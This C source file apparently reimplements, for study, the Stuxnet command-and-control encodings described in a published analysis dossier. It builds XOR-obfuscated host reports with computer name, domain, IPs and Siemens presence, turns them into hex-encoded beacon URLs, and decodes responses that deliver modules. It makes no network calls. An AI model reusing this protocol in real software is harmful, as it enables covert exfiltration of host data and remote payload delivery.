/*
 * c2.c -- the two encodings described in the C&C section of the dossier.
 *
 * Reported without ambiguity:
 *   - the logical system report (part 1 and part 2),
 *   - the 0xFF pass,
 *   - the two 31-byte XOR keys,
 *   - the server response header [size][command][module].
 *
 * Less clear from the published prose:
 *   - exactly which bytes the "data" parameter hex-encodes,
 *   - the contents of the clsid and six unknown bytes,
 *   - byte order of the IP dwords.
 * This model chooses the reading documented in docs/fidelity.md and keeps the
 * fixed fields zeroed rather than inventing plausible-looking values.
 */
#include "stuxnet.h"

#include <string.h>

const uint8_t stux_c2_request_key[31] = {
    0x67, 0xA9, 0x6E, 0x28, 0x90, 0x0D, 0x58, 0xD6, 0xA4, 0x5D,
    0xE2, 0x72, 0x66, 0xC0, 0x4A, 0x57, 0x88, 0x5A, 0xB0, 0x5C,
    0x6E, 0x45, 0x56, 0x1A, 0xBD, 0x7C, 0x71, 0x5E, 0x42, 0xE4,
    0xC1
};

const uint8_t stux_c2_response_key[31] = {
    0xF1, 0x17, 0xFA, 0x1C, 0xE2, 0x33, 0xC1, 0xD7, 0xBB, 0x77,
    0x26, 0xC0, 0xE4, 0x96, 0x15, 0xC4, 0x62, 0x2E, 0x2D, 0x18,
    0x95, 0xF0, 0xD8, 0xAD, 0x4B, 0x23, 0xBA, 0xDC, 0x4F, 0xD7,
    0x0C
};

uint32_t stux_ipv4_from_octets(uint8_t first, uint8_t second,
                               uint8_t third, uint8_t fourth)
{
    return (uint32_t)first |
           ((uint32_t)second << 8) |
           ((uint32_t)third << 16) |
           ((uint32_t)fourth << 24);
}

static void put_le16(uint8_t *out, uint16_t value)
{
    out[0] = (uint8_t)(value & 0xffu);
    out[1] = (uint8_t)((value >> 8) & 0xffu);
}

static void put_le32(uint8_t *out, uint32_t value)
{
    out[0] = (uint8_t)(value & 0xffu);
    out[1] = (uint8_t)((value >> 8) & 0xffu);
    out[2] = (uint8_t)((value >> 16) & 0xffu);
    out[3] = (uint8_t)((value >> 24) & 0xffu);
}

static uint32_t get_le32(const uint8_t *in)
{
    return (uint32_t)in[0] |
           ((uint32_t)in[1] << 8) |
           ((uint32_t)in[2] << 16) |
           ((uint32_t)in[3] << 24);
}

void stux_xor_repeating(uint8_t *data, size_t length,
                        const uint8_t *key, size_t key_length)
{
    if (data == NULL || key == NULL || key_length == 0u) {
        return;
    }
    for (size_t i = 0; i < length; ++i) {
        data[i] ^= key[i % key_length];
    }
}

static const char *safe_string(const char *s)
{
    return (s != NULL) ? s : "";
}

static bool fixed_text_valid(const char *text, size_t capacity)
{
    return memchr(text, '\0', capacity) != NULL;
}

static bool config_strings_valid(const stux_config *cfg)
{
    return cfg != NULL &&
           fixed_text_valid(cfg->good_domain_1, sizeof(cfg->good_domain_1)) &&
           fixed_text_valid(cfg->good_domain_2, sizeof(cfg->good_domain_2)) &&
           fixed_text_valid(cfg->c2_host_1, sizeof(cfg->c2_host_1)) &&
           fixed_text_valid(cfg->c2_url_1, sizeof(cfg->c2_url_1)) &&
           fixed_text_valid(cfg->c2_host_2, sizeof(cfg->c2_host_2)) &&
           fixed_text_valid(cfg->c2_url_2, sizeof(cfg->c2_url_2)) &&
           fixed_text_valid(cfg->s7p_path, sizeof(cfg->s7p_path));
}

size_t stux_c2_build_payload(const stux_config *cfg,
                             const stux_host_report *host,
                             uint8_t *out, size_t capacity)
{
    const char *computer;
    const char *domain;
    size_t computer_len;
    size_t domain_len;
    size_t s7p_len;
    size_t part1_len;
    size_t part2_len;
    size_t total;
    size_t p;

    if (!config_strings_valid(cfg) || host == NULL || out == NULL) {
        return 0;
    }

    computer = safe_string(host->computer_name);
    domain = safe_string(host->domain_name);
    computer_len = strlen(computer);
    domain_len = strlen(domain);
    s7p_len = strlen(cfg->s7p_path);

    /* Part 1: 18-byte fixed prefix, then two NUL-terminated strings. */
    part1_len = 0x12u + computer_len + 1u + domain_len + 1u;
    if (part1_len > 0xffu) {
        return 0; /* the length field in the report is a single byte */
    }
    part2_len = 0x11u + s7p_len + 1u;
    total = part1_len + part2_len;
    if (total > capacity) {
        return 0;
    }

    memset(out, 0, total);

    /* Part 1, offsets from the dossier's table on page 21. */
    out[0x00] = 1u;                          /* fixed value */
    out[0x01] = cfg->field_14;               /* cfg + 0x14 */
    out[0x02] = host->os_major;
    out[0x03] = host->os_minor;
    out[0x04] = host->os_sp_major;
    out[0x05] = (uint8_t)part1_len;          /* size of part 1 */
    out[0x06] = 0u;
    out[0x07] = 0u;
    put_le32(out + 0x08, cfg->sequence_id);  /* cfg + 0x10 */
    put_le16(out + 0x0c, 0u);                /* unknown word */
    put_le16(out + 0x0e, host->suite_mask);
    out[0x10] = 0u;
    out[0x11] = (uint8_t)(host->flags |
                         (host->siemens_present
                              ? STUX_C2_FLAG_SIEMENS_PRESENT
                              : 0u));

    p = 0x12u;
    memcpy(out + p, computer, computer_len);
    p += computer_len;
    out[p++] = 0u;
    memcpy(out + p, domain, domain_len);
    p += domain_len;
    out[p++] = 0u;
    /* p == part1_len */

    /* Part 2 begins immediately after part 1. */
    uint8_t *part2 = out + part1_len;
    put_le32(part2 + 0x00, host->ipv4[0]);
    put_le32(part2 + 0x04, host->ipv4[1]);
    put_le32(part2 + 0x08, host->ipv4[2]);
    put_le32(part2 + 0x0c, cfg->report_source); /* cfg + 0x9c */
    part2[0x10] = 0u;
    memcpy(part2 + 0x11, cfg->s7p_path, s7p_len);
    part2[0x11 + s7p_len] = 0u;

    /* "The payload data is then XOR-ed with the byte value 0xFF." (p. 21) */
    for (size_t i = 0; i < total; ++i) {
        out[i] ^= 0xffu;
    }

    return total;
}

size_t stux_c2_build_packet(const stux_config *cfg,
                            const stux_host_report *host,
                            uint8_t *out, size_t capacity)
{
    uint8_t payload[STUX_C2_STUDY_PACKET_MAX];
    size_t payload_len;
    size_t packet_len;

    if (out == NULL) {
        return 0;
    }
    payload_len = stux_c2_build_payload(cfg, host, payload, sizeof(payload));
    if (payload_len == 0u) {
        return 0;
    }
    packet_len = STUX_C2_PACKET_HEADER_LEN + payload_len;
    if (packet_len > capacity) {
        return 0;
    }

    memset(out, 0, STUX_C2_PACKET_HEADER_LEN);
    put_le32(out + 0x00, 1u);                            /* fixed value */
    /* out[0x04..0x13] = clsid (unknown; zero) */
    /* out[0x14..0x19] = six unknown bytes (zero) */
    put_le32(out + 0x1a, host->ipv4[0]);
    memcpy(out + STUX_C2_PACKET_HEADER_LEN, payload, payload_len);

    /* The payload is XOR-ed with the 31-byte key; the fixed header is not. */
    stux_xor_repeating(out + STUX_C2_PACKET_HEADER_LEN, payload_len,
                       stux_c2_request_key, sizeof(stux_c2_request_key));

    return packet_len;
}

size_t stux_c2_hex_encode(const uint8_t *data, size_t length,
                          char *out, size_t capacity)
{
    static const char hex[] = "0123456789ABCDEF";

    if (out == NULL || capacity == 0u || (data == NULL && length != 0u)) {
        return 0;
    }
    if (length > (SIZE_MAX - 1u) / 2u || capacity < length * 2u + 1u) {
        return 0;
    }
    for (size_t i = 0; i < length; ++i) {
        out[i * 2u]      = hex[(data[i] >> 4) & 0x0fu];
        out[i * 2u + 1u] = hex[data[i] & 0x0fu];
    }
    out[length * 2u] = '\0';
    return length * 2u;
}

static size_t append_text(char *out, size_t capacity, size_t pos,
                          const char *text)
{
    size_t n = strlen(text);

    if (pos >= capacity || n >= capacity - pos) {
        return SIZE_MAX;
    }
    memcpy(out + pos, text, n);
    out[pos + n] = '\0';
    return pos + n;
}

size_t stux_c2_build_query(const stux_config *cfg, unsigned server_index,
                           const stux_host_report *host,
                           char *out, size_t capacity)
{
    uint8_t packet[STUX_C2_STUDY_PACKET_MAX];
    size_t packet_len;
    const char *host_name;
    const char *url;
    const char *slash;
    size_t pos;
    size_t hex_len;

    if (out != NULL && capacity != 0u) {
        out[0] = '\0';
    }
    if (!config_strings_valid(cfg) || host == NULL || out == NULL ||
        capacity == 0u) {
        return 0;
    }

    if ((server_index & 1u) == 0u) {
        host_name = cfg->c2_host_1;
        url = cfg->c2_url_1;
    } else {
        host_name = cfg->c2_host_2;
        url = cfg->c2_url_2;
    }
    if (host_name[0] == '\0' || url[0] == '\0') {
        return 0;
    }
    slash = (url[0] == '/') ? "" : "/";

    packet_len = stux_c2_build_packet(cfg, host, packet, sizeof(packet));
    if (packet_len == 0u) {
        return 0;
    }

    pos = append_text(out, capacity, 0u, "http://");
    if (pos == SIZE_MAX) {
        goto fail;
    }
    pos = append_text(out, capacity, pos, host_name);
    if (pos == SIZE_MAX) {
        goto fail;
    }
    pos = append_text(out, capacity, pos, slash);
    if (pos == SIZE_MAX) {
        goto fail;
    }
    pos = append_text(out, capacity, pos, url);
    if (pos == SIZE_MAX) {
        goto fail;
    }
    pos = append_text(out, capacity, pos, "?data=");
    if (pos == SIZE_MAX) {
        goto fail;
    }

    hex_len = stux_c2_hex_encode(packet, packet_len, out + pos, capacity - pos);
    if (hex_len == 0u) {
        goto fail;
    }
    return pos + hex_len;

fail:
    out[0] = '\0';
    return 0;
}

bool stux_c2_decode_response(const uint8_t *encoded, size_t encoded_length,
                             uint8_t *plain, size_t plain_capacity,
                             stux_c2_response *response)
{
    uint32_t module_size;
    uint8_t command;

    if (response != NULL) {
        *response = (stux_c2_response){ 0 };
    }
    if (encoded == NULL || plain == NULL || response == NULL ||
        encoded_length < 5u || encoded_length > plain_capacity) {
        return false;
    }
    memcpy(plain, encoded, encoded_length);
    stux_xor_repeating(plain, encoded_length,
                       stux_c2_response_key, sizeof(stux_c2_response_key));

    module_size = get_le32(plain);
    command = plain[4];
    if (command > 1u) {
        return false;
    }
    if ((uint64_t)module_size > (uint64_t)(encoded_length - 5u)) {
        return false;
    }

    response->module_size = module_size;
    response->command = command;
    response->module = plain + 5;
    return true;
}

size_t stux_c2_build_response(uint8_t command, const uint8_t *module,
                              size_t module_length, uint8_t *encoded,
                              size_t capacity)
{
    size_t total;

    if (encoded == NULL || command > 1u ||
        (module == NULL && module_length != 0u) ||
        module_length > (size_t)UINT32_MAX ||
        module_length > SIZE_MAX - 5u) {
        return 0;
    }
    total = 5u + module_length;
    if (total > capacity) {
        return 0;
    }

    put_le32(encoded, (uint32_t)module_length);
    encoded[4] = command;
    if (module_length != 0u) {
        memcpy(encoded + 5, module, module_length);
    }
    stux_xor_repeating(encoded, total,
                       stux_c2_response_key, sizeof(stux_c2_response_key));
    return total;
}
